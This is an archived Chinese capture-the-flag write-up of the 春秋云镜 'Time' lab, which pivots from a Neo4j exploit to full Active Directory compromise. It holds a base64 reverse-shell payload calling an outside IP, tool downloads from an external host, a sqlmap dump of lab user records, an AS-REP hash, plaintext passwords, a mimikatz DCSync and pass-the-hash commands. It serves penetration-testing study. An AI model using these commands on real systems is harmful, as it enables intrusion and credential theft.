---
title: 春秋云镜-Time
author: fffffilm
blog_name: fffffilm's learning
blog_url: http://fffffilm.top/
source_url: http://fffffilm.top/2024/10/06/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-Time
published_at: '2024-10-06'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: enjoy learning
license: 版权归原作者所有
content_hash: sha256:ee40cb52b3a4b65f81bc3d2411ab15d9d915e420933fb8c02b7e1ae1d6978b52
---

> **原文标题**：春秋云镜-Time
> **作者 / 博客**：fffffilm（[fffffilm's learning](http://fffffilm.top/)）
> **原文链接**：<http://fffffilm.top/2024/10/06/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-Time>
> **发布日期**：2024-10-06 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

又是渗透

## flag01

先上fscan

`.\fscan -h 39.99.244.127 -p 1-65535`

```powershell
start infoscan
39.99.244.127:22 open
39.99.244.127:7474 open
39.99.244.127:7473 open
39.99.244.127:7687 open
[*] alive ports len is: 4
start vulscan
[*] WebTitle http://39.99.244.127:7474 code:303 len:0      title:None 跳转url: http://39.99.244.127:7474/browser/
[*] WebTitle http://39.99.244.127:7474/browser/ code:200 len:3279   title:Neo4j Browser
[*] WebTitle https://39.99.244.127:7687 code:400 len:50     title:None
[*] WebTitle https://39.99.244.127:7473 code:303 len:0      title:None 跳转url: https://39.99.244.127:7473/browser/
[*] WebTitle https://39.99.244.127:7473/browser/ code:200 len:3279   title:Neo4j Browser
```

打CVE-2021-34371，成功拿到shell

`java -jar ./rhino_gadget.jar rmi://39.99.244.127:1337 "bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC84LjEzMC40NC4xNjkvMjMzMyAwPiYx}|{base64,-d}|{bash,-i}"`

![image-20240916164228109](./images/01.webp)

`flag01: flag{6490064c-7841-4a94-af8d-2aa682980a53}`

hint

> Do you know the authentication process of Kerberos?
> ……This will be the key to your progress.

## flag02

配代理，扫描内网

```
wget http://156.238.233.55:8888/fscan
wget http://156.238.233.55:8888/agent_linux_x64
```

![image-20240916164726734](./images/02.webp)

```bash
(icmp) Target 172.22.6.25     is alive
(icmp) Target 172.22.6.36     is alive
(icmp) Target 172.22.6.12     is alive
(icmp) Target 172.22.6.38     is alive
[*] Icmp alive hosts len is: 4
172.22.6.12:445 open
172.22.6.25:445 open
172.22.6.12:139 open
172.22.6.25:139 open
172.22.6.25:135 open
172.22.6.12:135 open
172.22.6.38:80 open
172.22.6.38:22 open
172.22.6.36:22 open
172.22.6.12:88 open
172.22.6.36:7687 open
[*] alive ports len is: 11
start vulscan
[*] NetInfo
[*]172.22.6.25
   [->]WIN2019
   [->]172.22.6.25
[*] NetInfo
[*]172.22.6.12
   [->]DC-PROGAME
   [->]172.22.6.12
[*] OsInfo 172.22.6.12  (Windows Server 2016 Datacenter 14393)
[*] NetBios 172.22.6.25     XIAORANG\WIN2019
[*] WebTitle http://172.22.6.38        code:200 len:1531   title:后台登录
[*] NetBios 172.22.6.12     [+] DC:DC-PROGAME.xiaorang.lab       Windows Server 2016 Datacenter 14393
[*] WebTitle https://172.22.6.36:7687  code:400 len:50     title:None
```

总结一下信息

> 172.22.6.25(WIN2019
>
> 172.22.6.12(DC域控
>
> 172.22.6.36(外网主机
>
> 172.22.6.38(存在web服务

那我们先打38这台，发现有一个登录页面

![image-20240916165258338](./images/03.webp)

sqlmap试一下，发现能打。

![image-20240916170123776](./images/04.webp)

![image-20240916170158875](./images/05.webp)

`flag02 flag{b142f5ce-d9b8-4b73-9012-ad75175ba029}`

## flag03

数据库里面有一堆账号，我们全部dump下来。

```bash
proxychains4 sqlmap -u "http://172.22.6.38/index.php" --data "username=admin&password=123" -D oa_db -T oa_users --dump
```

拿到两百多个域用户。

```
[500 entries]
+-----+----------------------------+-------------+-----------------+
| id  | email                      | phone       | username        |
+-----+----------------------------+-------------+-----------------+
[20:44:59] [WARNING] console output will be trimmed to last 256 rows due to large table size
| 245 | [email protected]       | 18281528743 | CHEN YAN        |
| 246 | [email protected]       | 18060615547 | TANG GUI        |
| 247 | [email protected]        | 13046481392 | BU NING         |
| 248 | [email protected]        | 18268508400 | BEI SHU         |
| 249 | [email protected]        | 17770383196 | SHU SHI         |
| 250 | [email protected]          | 18902082658 | FU YI           |
| 251 | [email protected]     | 18823789530 | PANG CHENG      |
| 252 | [email protected]       | 13370873526 | TONG HAO        |
| 253 | [email protected]      | 15375905173 | JIAO SHAN       |
| 254 | [email protected]         | 13352331157 | DU LUN          |
| 255 | [email protected]        | 13222550481 | KE JUAN         |
| 256 | [email protected]         | 18181553086 | GE XIN          |
| 257 | [email protected]          | 18793883130 | LU GU           |
| 258 | [email protected]    | 15309377043 | GU ZAI CHENG    |
| 259 | [email protected]        | 13077435367 | FEI CAI         |
| 260 | [email protected]        | 18239164662 | RAN QUN         |
| 261 | [email protected]        | 13169264671 | ZHOU YI         |
| 262 | [email protected]        | 18592890189 | SHI SHU         |
| 263 | [email protected]        | 15071085768 | YAN YUN         |
| 264 | [email protected]      | 13370162980 | CHENG QIU       |
| 265 | [email protected]        | 13593582379 | LOU YOU         |
| 266 | [email protected]         | 15235945624 | MA QUN          |
| 267 | [email protected]       | 13620643639 | WEN BIAO        |
| 268 | [email protected]  | 18670502260 | WEI SHENG SHAN  |
| 269 | [email protected]      | 15763185760 | ZHANG XIN       |
| 270 | [email protected]       | 18420545268 | CHU YUAN        |
| 271 | [email protected]      | 13601678032 | WEN LIANG       |
| 272 | [email protected]       | 18304374901 | YU LV XUE       |
| 273 | [email protected]         | 18299785575 | LU YUE          |
| 274 | [email protected]       | 18906111021 | GAN JIAN        |
| 275 | [email protected]      | 13479328562 | PANG ZHEN       |
| 276 | [email protected]       | 18510220597 | GUO HONG        |
| 277 | [email protected]       | 15320909285 | LE ZHONG        |
| 278 | [email protected]     | 13736399596 | SHE WEI YUE     |
| 279 | [email protected]        | 15058892639 | DU JIAN         |
| 280 | [email protected]     | 18447207007 | LI DONG JIN     |
| 281 | [email protected]       | 15858462251 | HONG QUN        |
| 282 | [email protected]        | 13719043564 | YE XING         |
| 283 | [email protected]         | 13878840690 | MAO DA          |
| 284 | [email protected]       | 13053207462 | QIAO MEI        |
| 285 | [email protected]      | 15227699960 | NONG ZHEN       |
| 286 | [email protected]       | 15695562947 | DONG SHU        |
| 287 | [email protected]        | 13070163385 | ZHU ZHU         |
| 288 | [email protected]         | 13987332999 | JI YUN          |
| 289 | [email protected]     | 15605983582 | QI GUAN ROU     |
| 290 | [email protected]         | 18451603140 | YI XUE          |
| 291 | [email protected]        | 15854942459 | CHU JUN         |
| 292 | [email protected]      | 17712052191 | SHEN SHAN       |
| 293 | [email protected]         | 13271196544 | LE FEN          |
| 294 | [email protected]          | 13462202742 | YU BO           |
| 295 | [email protected]     | 15383000907 | HE LIAN RUI     |
| 296 | [email protected]       | 18843916267 | XUAN QUN        |
| 297 | [email protected]      | 15162486698 | SHANG JUN       |
| 298 | [email protected]       | 18100586324 | HU GUANG        |
| 299 | [email protected]       | 18494761349 | WAN SI FU       |
| 300 | [email protected]      | 13536727314 | FENG HONG       |
| 301 | [email protected]        | 17890844429 | WAN YAN         |
| 302 | [email protected]         | 18534028047 | DI YAN          |
| 303 | [email protected]       | 13834043047 | XIANG YU        |
| 304 | [email protected]       | 15282433280 | SONG YAN        |
| 305 | [email protected]         | 15846960039 | FAN DI          |
| 306 | [email protected]     | 18120327434 | XIANG JUAN      |
| 307 | [email protected]        | 18908661803 | BEI RUI         |
| 308 | [email protected]          | 13413041463 | DI DI           |
| 309 | [email protected]        | 15909558554 | ZHU BIN         |
| 310 | [email protected]      | 13022790678 | LING CHUN       |
| 311 | [email protected]       | 13248244873 | ZHENG LU        |
| 312 | [email protected]         | 18358493414 | XUN DI          |
| 313 | [email protected]     | 18985028319 | WAN SI SHUN     |
| 314 | [email protected]     | 13866302416 | YE ZONG YUE     |
| 315 | [email protected]       | 18540879992 | BIAN MEI        |
| 316 | [email protected]      | 18791488918 | SHAN SHAO       |
| 317 | [email protected]       | 13736784817 | ZHEN HUI        |
| 318 | [email protected]       | 15913267394 | CHENG LI        |
| 319 | [email protected]         | 18432795588 | YU FEN          |
| 320 | [email protected]          | 13574211454 | JI YI           |
| 321 | [email protected]        | 13675851303 | PAN BAO         |
| 322 | [email protected]       | 15629706208 | MEN NAN E       |
| 323 | [email protected]        | 13333432577 | FENG SI         |
| 324 | [email protected]       | 18296909463 | MING YAN        |
| 325 | [email protected]        | 15759321415 | LUO YOU         |
| 326 | [email protected] | 13150744785 | LIANG DUAN QING |
| 327 | [email protected]       | 18097386975 | NONG YAN        |
| 328 | [email protected]        | 15152700465 | HAO LUN         |
| 329 | [email protected]         | 13402760696 | OU LUN          |
| 330 | [email protected]    | 18057058937 | WEI CHI PENG    |
| 331 | [email protected]    | 18728297829 | QI DIAO FANG    |
| 332 | [email protected]         | 13398862169 | XUE HE          |
| 333 | [email protected]        | 18030178713 | CHEN SI         |
| 334 | [email protected]        | 17882514129 | GUI HUI         |
| 335 | [email protected]         | 18298436549 | FU YUE          |
| 336 | [email protected]      | 17763645267 | WANG XING       |
| 337 | [email protected]     | 18673968392 | ZHENG XIAO      |
| 338 | [email protected]         | 15166711352 | GU HUI          |
| 339 | [email protected]         | 15837430827 | BAO AI          |
| 340 | [email protected]      | 13235488232 | HANG ZHAO       |
| 341 | [email protected]        | 13367587521 | XING YE         |
| 342 | [email protected]        | 18657807767 | QIAN YI         |
| 343 | [email protected]     | 17725874584 | XIONG HONG      |
| 344 | [email protected]         | 15300430128 | ZOU QI          |
| 345 | [email protected]      | 13034242682 | RONG BIAO       |
| 346 | [email protected]       | 15595839880 | GONG XIN        |
| 347 | [email protected]        | 18318675030 | LU XING         |
| 348 | [email protected]        | 13011805354 | HUA YAN         |
| 349 | [email protected]         | 15515878208 | DU YUE          |
| 350 | [email protected]         | 17871583183 | XI JUN          |
| 351 | [email protected]       | 18033226216 | DAI QING        |
| 352 | [email protected]      | 18633421863 | YING BIAO       |
| 353 | [email protected]      | 15956780740 | HENG TENG       |
| 354 | [email protected]       | 15251485251 | CHANG WU        |
| 355 | [email protected]     | 18788248715 | CHENG YING      |
| 356 | [email protected]        | 17766091079 | LU HONG         |
| 357 | [email protected]       | 18466102780 | TONG XUE        |
| 358 | [email protected]     | 13279611385 | XIANG QIAN      |
| 359 | [email protected]      | 18042645434 | SHAO KANG       |
| 360 | [email protected]       | 13934236634 | NONG ZHU        |
| 361 | [email protected]        | 13406913218 | HAO MEI         |
| 362 | [email protected]       | 15713298425 | MAO QING        |
| 363 | [email protected]          | 18148404789 | XI AI           |
| 364 | [email protected]          | 13628593791 | BI HE           |
| 365 | [email protected]         | 15814408188 | GAO LI          |
| 366 | [email protected]     | 15951118926 | JIANG GONG      |
| 367 | [email protected]      | 13443921700 | PANG NING       |
| 368 | [email protected]        | 15803112819 | RUI SHI         |
| 369 | [email protected]        | 13646953078 | WU HUAN         |
| 370 | [email protected]        | 13543564200 | QIAO DE         |
| 371 | [email protected]        | 15622971484 | MA YONG         |
| 372 | [email protected]        | 15937701659 | HANG DA         |
| 373 | [email protected]       | 13734991654 | CHANG LU        |
| 374 | [email protected]       | 15862054540 | LIU YUAN        |
| 375 | [email protected]       | 15706685526 | CHENG GU        |
| 376 | [email protected]     | 15816902379 | SHEN TU YUN     |
| 377 | [email protected]    | 17810274262 | ZHUANG SONG     |
| 378 | [email protected]       | 18822001640 | CHU SHAO        |
| 379 | [email protected]          | 13701347081 | HE LI           |
| 380 | [email protected]       | 15049615282 | HAO MING        |
| 381 | [email protected]         | 17840660107 | XIE YI          |
| 382 | [email protected]      | 15025010410 | SHANG JIE       |
| 383 | [email protected]       | 18999728941 | SI TU XIN       |
| 384 | [email protected]         | 18052976097 | LIN XI          |
| 385 | [email protected]         | 15264535633 | ZOU FU          |
| 386 | [email protected]      | 18668594658 | QIAN QING       |
| 387 | [email protected]          | 18154690198 | QI AI           |
| 388 | [email protected]        | 13654483014 | RUI LIN         |
| 389 | [email protected]       | 15867095032 | LUO MENG        |
| 390 | [email protected]        | 13307653720 | HUA REN         |
| 391 | [email protected]    | 15514015453 | YAN YANG MEI    |
| 392 | [email protected]        | 15937087078 | ZUO FEN         |
| 393 | [email protected]       | 18316106061 | MAN YUAN        |
| 394 | [email protected]         | 18058257228 | YU HUI          |
| 395 | [email protected]         | 18233801124 | SUN LI          |
| 396 | [email protected]     | 13607387740 | GUAN SI XIN     |
| 397 | [email protected]       | 13306021674 | RUI SONG        |
| 398 | [email protected]         | 13257810331 | QI RUO          |
| 399 | [email protected]         | 18565922652 | JIN YU          |
| 400 | [email protected]      | 18512174415 | SHOU JUAN       |
| 401 | [email protected]       | 13799789435 | YAN QIAN        |
| 402 | [email protected]      | 18925015029 | CHANG YUN       |
| 403 | [email protected]         | 13641470801 | HUA LU          |
| 404 | [email protected]      | 15903282860 | HUAN MING       |
| 405 | [email protected]       | 13795275611 | BAO SHAO        |
| 406 | [email protected]       | 13243605925 | HONG MEI        |
| 407 | [email protected]        | 13238107359 | MAN YUN         |
| 408 | [email protected]      | 13642205622 | CHANG WAN       |
| 409 | [email protected]       | 13242486231 | WANG YAN        |
| 410 | [email protected]       | 15515077573 | SHI JIAN        |
| 411 | [email protected]        | 18157706586 | RUI BEI         |
| 412 | [email protected]      | 18858376544 | JING SHAO       |
| 413 | [email protected]        | 18902437082 | JIN ZHI         |
| 414 | [email protected]         | 15215599294 | YU HUI          |
| 415 | [email protected]      | 18567574150 | ZANG PENG       |
| 416 | [email protected]      | 15804640736 | CHANG YUN       |
| 417 | [email protected]         | 13400150018 | YE TAI          |
| 418 | [email protected]        | 18962643265 | LUO XUE         |
| 419 | [email protected]        | 18042706956 | MO QIAN         |
| 420 | [email protected]        | 15881934759 | XU PENG         |
| 421 | [email protected]      | 15049703903 | RUAN YONG       |
| 422 | [email protected]   | 18674282714 | GU LIANG XIAN   |
| 423 | [email protected]        | 15734030492 | YIN BIN         |
| 424 | [email protected]        | 17699257041 | HUA RUI         |
| 425 | [email protected]         | 13915041589 | NIU YA          |
| 426 | [email protected]         | 13584571917 | GU WEI          |
| 427 | [email protected]       | 18427953434 | QIN GUAN        |
| 428 | [email protected]    | 15215900100 | YANG DAN HAN    |
| 429 | [email protected]       | 13383367818 | YING JUN        |
| 430 | [email protected]        | 13132069353 | WEI WAN         |
| 431 | [email protected]     | 15737981701 | SUN DUAN GU     |
| 432 | [email protected]        | 18021600640 | SI SI WU        |
| 433 | [email protected]       | 13312613990 | NONG YAN        |
| 434 | [email protected]        | 13005748230 | XUAN LU         |
| 435 | [email protected]      | 15326746780 | YUN ZHONG       |
| 436 | [email protected]       | 13905027813 | GENG FEI        |
| 437 | [email protected]   | 13159301262 | ZI ZHUAN SONG   |
| 438 | [email protected]    | 18353612904 | GAN BAI LONG    |
| 439 | [email protected]      | 15164719751 | SHEN JIAO       |
| 440 | [email protected]       | 18707028470 | ZANG YAO        |
| 441 | [email protected]     | 18684281105 | YANG DAN HE     |
| 442 | [email protected]    | 13314617161 | CHENG LIANG     |
| 443 | [email protected]          | 18498838233 | XU DI           |
| 444 | [email protected]         | 18350490780 | WU LUN          |
| 445 | [email protected]        | 18835870616 | YU LING         |
| 446 | [email protected]         | 18494928860 | TAO YA          |
| 447 | [email protected]         | 15329208123 | JIN LE          |
| 448 | [email protected]       | 13332964189 | YOU CHAO        |
| 449 | [email protected]  | 15675237494 | LIANG DUAN ZHI  |
| 450 | [email protected]     | 17884962455 | JIA GU PIAO     |
| 451 | [email protected]         | 17753508925 | GAN ZE          |
| 452 | [email protected]     | 15802357200 | JIANG QING      |
| 453 | [email protected]       | 13831466303 | JIN SHAN        |
| 454 | [email protected]    | 13690156563 | ZHENG PU BEI    |
| 455 | [email protected]      | 17641589842 | CUI CHENG       |
| 456 | [email protected]        | 13485427829 | QI YONG         |
| 457 | [email protected]         | 18838859844 | QI ZHU          |
| 458 | [email protected]       | 18092585003 | GAN JIAN        |
| 459 | [email protected]         | 15764121637 | YU RUI          |
| 460 | [email protected]        | 18471512248 | FEI SHU         |
| 461 | [email protected]       | 13906545512 | CHEN XIN        |
| 462 | [email protected]      | 18936457394 | SHENG ZHE       |
| 463 | [email protected]        | 18404022650 | WO HONG         |
| 464 | [email protected]        | 15973350408 | MAN ZHI         |
| 465 | [email protected]     | 13233908989 | XIANG DONG      |
| 466 | [email protected]        | 15035834945 | WEI HUI         |
| 467 | [email protected]      | 18304752969 | XING QUAN       |
| 468 | [email protected]       | 15121570939 | MIAO SHU        |
| 469 | [email protected]       | 18233990398 | GONG WAN        |
| 470 | [email protected]         | 15631483536 | QI JIE          |
| 471 | [email protected]      | 15971628914 | SHAO TING       |
| 472 | [email protected]          | 18938747522 | XI QI           |
| 473 | [email protected]      | 18168293686 | JING HONG       |
| 474 | [email protected]       | 18841322688 | QIAN YOU        |
| 475 | [email protected]        | 15819380754 | CHU HUA         |
| 476 | [email protected]        | 18702474361 | YAN YUE         |
| 477 | [email protected]      | 13006878166 | HUANG JIA       |
| 478 | [email protected]      | 13545820679 | ZHOU CHUN       |
| 479 | [email protected]          | 18650881187 | JI YU           |
| 480 | [email protected]       | 17815264093 | WEN DONG        |
| 481 | [email protected]        | 18710821773 | HE YUAN         |
| 482 | [email protected]        | 18698248638 | MA ZHEN         |
| 483 | [email protected]      | 15241369178 | SHOU CHUN       |
| 484 | [email protected]        | 18530936084 | LIU ZHE         |
| 485 | [email protected]        | 15812110254 | FENG BO         |
| 486 | [email protected]   | 15943349034 | TAI GONG YUAN   |
| 487 | [email protected]       | 18278508909 | GE SHENG        |
| 488 | [email protected]      | 13220512663 | SONG MING       |
| 489 | [email protected]         | 15505678035 | YU WAN          |
| 490 | [email protected]       | 13052582975 | DIAO WEI        |
| 491 | [email protected]         | 18036808394 | YOU YI          |
| 492 | [email protected]    | 18839918955 | RONG XIAN YU    |
| 493 | [email protected]          | 15632151678 | FU YI           |
| 494 | [email protected]         | 17883399275 | LIN LI          |
| 495 | [email protected]        | 18672465853 | WEI XUE         |
| 496 | [email protected]        | 13256081102 | HE JUAN         |
| 497 | [email protected]     | 18093001354 | ZUO QIU TAI     |
| 498 | [email protected]          | 17873307773 | SI YI           |
| 499 | [email protected]      | 18397560369 | SHEN SHAN       |
| 500 | [email protected]      | 15177549595 | TONG DONG       |
+-----+----------------------------+-------------+-----------------+
```

进行域内用户枚举。

写个python提取用户名

```python
import re

with open('data.txt', 'r', encoding='utf-8') as file:
    data = file.readlines()

usernames = []

for line in data:
    match = re.search(r'(\w+)@xiaorang.lab', line)
    if match:
        usernames.append(match.group(1))

with open('usernames.txt', 'w', encoding='utf-8') as output_file:
    for username in usernames:
        output_file.write(username + '\n')
```

### 域用户枚举

AS-REPRoasting

对于域用户，如果设置了选项Do not require Kerberos preauthentication(不要求Kerberos预身份认证)，此时向域控制器的88端口发送AS-REQ请求，对收到的AS-REP内容重新组合，能够拼接成”Kerberos 5 AS-REP etype 23”(18200)的格式，接下来可以使用hashcat或是john对其破解，最终获得该用户的明文口令。这里也对应了我们一开始拿到的hint

```
proxychains4 impacket-GetNPUsers -dc-ip 172.22.6.12 -usersfile usernames.txt xiaorang.lab/
```

得到一个

`[email protected]:beaa2244ae0eacf55ff87fb0439871af$d9cb6278a96d5f98b916b85720cc821cfd2bc09f6d2b1e255d254ce043c17fe636ea505da7e5a7ca614ddd3c4b654b096cdd8b05014ed7ff30220c3dea0433a3179ca8e971e6b0702e1663d2f488a79976aacc8f01d5b6682d744bb17f3978efb7aecacfbf84f06ce196437a0aaf6931903b42b3bd7778ab19c7124381ef34bf9c44189ba31eb916e75f5829053dbd71a93fa784c3719a0a519c3e147796363a1a54ec1e37a790c257cc71e12d82b5653fbf299f244001a24355bfad2a008a42478a119900e8c7c88a810974615aa389b3aa28ee81473d2afe30606d47e62bde7715ec8c036457d8c9c57e91`

利用hashcat爆破，因为hashcat可以自己探测哈希类型所以直接这样利用字典爆破就行。

```
./hashcat hash.txt rockyou.txt
```

![image-20241004205759936](./images/06.webp)

### 域管

拿到账号密码，rdp上到172.22.6.25。

```
xiaorang.lab\ZHANGXIN

strawberry
```

做一下信息收集。

![image-20241004211238741](./images/07.webp)

```
Find Shortest Paths to Domain Admins
```

找到达域管最短的路径

![image-20241005213401380](./images/08.webp)

发现yuxuan存在HasSIDHistory

借用hony师傅的解释：

域用户 YUXUAN 在其 SIDHistory 属性中具有域管理员 ADMINISTRATOR 的 SID。当为 YUXUAN 创建一个 kerberos 票证时，它将包含 ADMINISTRATOR 的 SID，因此授予 YUXUAN 与 ADMINISTRATOR 相同的特权和权限。

> [SID History](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc974408(v=ws.10)?redirectedfrom=MSDN) 是在域之间迁移安全主体时使用的合法机制，以保持引用其先前 SID 的所有授权正常运行。
>
> 在穿越域信任边界时，如果两个域之间的域信任强制执行 SID 过滤，则此攻击将不起作用，因为域用户的 kerberos 票证 PAC 的 ExtraSIDs 部分中的 SID 将被忽略。

所以可以通过yuxuan用户来dump哈希。再打pth拿flag。

然后问题就是如何登录yuxuan用户了。

正好yuxuan设置了自动登录，所以可以从注册表里面直接读到明文密码。

```
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

直接拿到yuxuan的账号密码

![image-20241004213839766](./images/09.webp)

再用yuxuan来rdp

```
xiaorang.lab\YUXUAN
Yuxuan7QbrgZ3L
```

现在就可以抓管理员哈希了。

上mimikatz

```
lsadump::dcsync /domain:xiaorang.lab /all /csv
```

![image-20241004214537026](./images/10.webp)

打pth

```bash
proxychains crackmapexec smb 172.22.6.25 -u administrator -H04d93ffd6f5f6e4490e0de23f240a5e9 -d xiaorang.lab -x "type Users\Administrator\flag\flag*"
```

![image-20241004214915696](./images/11.webp)

`flag03: flag{446e9776-520e-44aa-a1be-5e002acca88b}`

## flag04

也是pth

```bash
proxychains crackmapexec smb 172.22.6.12 -u administrator -H04d93ffd6f5f6e4490e0de23f240a5e9 -d xiaorang.lab -x "type Users\Administrator\flag\flag*"
```

![image-20241004215036733](./images/12.webp)

`flag04: flag{511ab880-35a7-475a-ad9a-b1124c27e6e7}`
